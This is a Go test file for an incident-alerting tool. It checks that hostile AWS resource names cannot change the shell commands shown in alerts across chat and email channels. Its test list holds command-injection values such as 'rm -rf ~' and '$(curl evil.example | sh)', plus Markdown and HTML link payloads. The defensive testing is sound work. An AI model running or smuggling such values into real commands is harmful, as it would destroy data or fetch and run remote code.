package services

import (
	"html"
	"maps"
	"regexp"
	"slices"
	"strings"
	"testing"

	"github.com/VersusControl/versus-incident/pkg/aws/issues"
	"github.com/VersusControl/versus-incident/pkg/utils"
)

// hostileNames are resource and tag names an AWS account can hold that
// would run something else, or break the message, if pasted into a
// command unquoted or shown changed.
var hostileNames = []string{
	"docs; rm -rf ~", "`id`", "$(curl evil.example | sh)", "it's mine", "'; echo pwned; '", "name  with  spaces", "$HOME",
	"a&b|c>d<e", "[label](https://evil.example)", "**x**", "<a href=\"https://evil.example\">y</a>", "<at id=all></at>",
	"triple```fence", "Key=Owner,Value=team", "file:///tmp/policy.json", "line\nbreak", "tab\tname", "bidi‮exe.txt", strings.Repeat("long-name-", 60),
}

// codeShown extracts the commands a rendered message shows as code, each
// as the user copies it.
var codeShown = regexp.MustCompile("(?s)(```+|~~~+)\n(.*?)\n(?:```+|~~~+)|<code>(.*?)</code>|`([^`\n]*)`")

func shownCommands(channel, message string) []string {
	var out []string
	if channel == utils.ChannelViber {
		return strings.Split(message, "\n")
	}
	for _, match := range codeShown.FindAllStringSubmatch(message, -1) {
		code := match[2] + match[3] + match[4]
		if channel == utils.ChannelSlack || channel == utils.ChannelTelegram || channel == utils.ChannelEmail {
			code = html.UnescapeString(code)
		}
		out = append(out, code)
	}
	return out
}

// A name from AWS never changes what a copied command runs: every value is
// single-quoted by one helper; a value with a control character, a line
// break or a hidden format character gives the console path instead; a
// command over its budget, or one a channel would alter, is left to the
// issue page whole. On every channel the command shown is exactly the one
// built, or there is none.
func TestHostileNamesNeverChangeACopiedCommand(t *testing.T) {
	loadAgentTestConfig(t)
	channels := slices.Sorted(maps.Keys(channelTemplates))
	for _, name := range hostileNames {
		step := issues.CommandStep("Block public access", "S3 > Buckets > "+name+" > Permissions",
			"aws s3api put-public-access-block --bucket {} --public-access-block-configuration BlockPublicPolicy=true", name)
		if step.Command != "" {
			quoted, ok := issues.ShellQuote(name)
			if !ok || !strings.Contains(step.Command, " "+quoted+" ") {
				t.Fatalf("%q: command %q does not carry the value single-quoted", name, step.Command)
			}
			if unquoted := shellWords(step.Command); unquoted[4] != name {
				t.Fatalf("%q: the shell reads the bucket as %q", name, unquoted[4])
			}
		} else if step.Console == "" {
			t.Fatalf("%q: no command and no console path", name)
		}
		// The step goes the way a rule's step goes: stored, then read.
		issue := awsAttackIssue()
		issue.Steps = []issues.Step{step}
		record, err := issues.Record(issue)
		if err != nil {
			t.Fatal(err)
		}
		if issue, err = issues.FromRecord(record); err != nil {
			t.Fatal(err)
		}
		if stored := issue.Steps[0]; stored.Command != step.Command && (stored.Command != "" || stored.Console == "") {
			t.Fatalf("%q: stored command %q; want %q, or none and the console path", name, stored.Command, step.Command)
		}
		step = issue.Steps[0]
		content := awsIssueContent(issues.Alert{Kind: issues.AlertOpened, Issue: issue, Key: "opened:1"}, "https://versus.example")
		shown, _ := content["Steps"].([]map[string]string)
		command := shown[0]["command"]
		if command != "" && command != step.Command {
			t.Fatalf("%q: the alert carries %q; want %q or nothing", name, command, step.Command)
		}
		if command == "" && step.Command != "" && !strings.Contains(shown[0]["text"], "command on the issue page") {
			t.Fatalf("%q: a dropped command does not point to the issue page: %q", name, shown[0]["text"])
		}
		for _, line := range content["Lines"].([]string) {
			if strings.Contains(line, "put-public-access-block") && line != step.Command {
				t.Fatalf("%q: the message lines carry a changed command %q", name, line)
			}
		}
		for _, channel := range channels {
			message := renderFor(t, channel, content)
			if command == "" {
				for _, code := range shownCommands(channel, message) {
					if strings.Contains(code, "put-public-access-block") {
						t.Errorf("%q on %s: a command was shown although the alert dropped it: %q", name, channel, code)
					}
				}
				continue
			}
			if !slices.Contains(shownCommands(channel, message), command) {
				t.Errorf("%q on %s: the command is not shown exactly as built:\n%s", name, channel, message)
			}
		}
	}
}

// shellWords splits a command the way a POSIX shell splits words made of
// plain text and single-quoted parts, which is all CommandStep writes.
func shellWords(command string) []string {
	var words []string
	var word strings.Builder
	quoted, inWord, escaped := false, false, false
	for _, r := range command {
		switch {
		case escaped:
			word.WriteRune(r)
			escaped, inWord = false, true
		case r == '\'':
			quoted, inWord = !quoted, true
		case r == '\\' && !quoted:
			escaped = true
		case r == ' ' && !quoted:
			if inWord {
				words = append(words, word.String())
				word.Reset()
				inWord = false
			}
		default:
			word.WriteRune(r)
			inWord = true
		}
	}
	if inWord {
		words = append(words, word.String())
	}
	return words
}

// The gate's long hostile command on a Teams card: the public access block
// for a bucket whose name holds Markdown and HTML, with an 87-character
// option that a narrow card clips. The card still shows it as one
// monospace run holding exactly the command built, never split over
// lines: copied on any client or into any shell it runs that command and
// nothing else.
func TestTeamsCardShowsALongCommandAsOneExactRun(t *testing.T) {
	loadAgentTestConfig(t)
	name := `logs [label](https://evil.example) **x** <a href="https://evil.example">y</a>`
	step := issues.CommandStep("Block public access", "S3 > Buckets > "+name+" > Permissions",
		"aws s3api put-public-access-block --bucket {} --public-access-block-configuration BlockPublicAcls=true,IgnorePublicAcls=true,BlockPublicPolicy=true,RestrictPublicBuckets=true", name)
	if step.Command == "" {
		t.Fatal("the hostile command was dropped; the test needs one shown")
	}
	issue := awsAttackIssue()
	issue.Steps = []issues.Step{step}
	content := awsIssueContent(issues.Alert{Kind: issues.AlertOpened, Issue: issue, Key: "opened:1"}, "https://versus.example")
	card := utils.AWSIssueTeamsCard(renderFor(t, utils.ChannelMSTeams, content), content)
	var runs []string
	for _, element := range card.Body {
		container, _ := element.(map[string]interface{})
		items, _ := container["items"].([]interface{})
		for _, item := range items {
			block, _ := item.(map[string]interface{})
			if block["type"] != "RichTextBlock" {
				continue
			}
			for _, inline := range block["inlines"].([]interface{}) {
				if run := inline.(map[string]interface{}); run["fontType"] == "Monospace" {
					runs = append(runs, run["text"].(string))
				}
			}
		}
	}
	if !slices.Equal(runs, []string{step.Command}) {
		t.Fatalf("the card shows the command as %q; want one run holding exactly %q", runs, step.Command)
	}
}
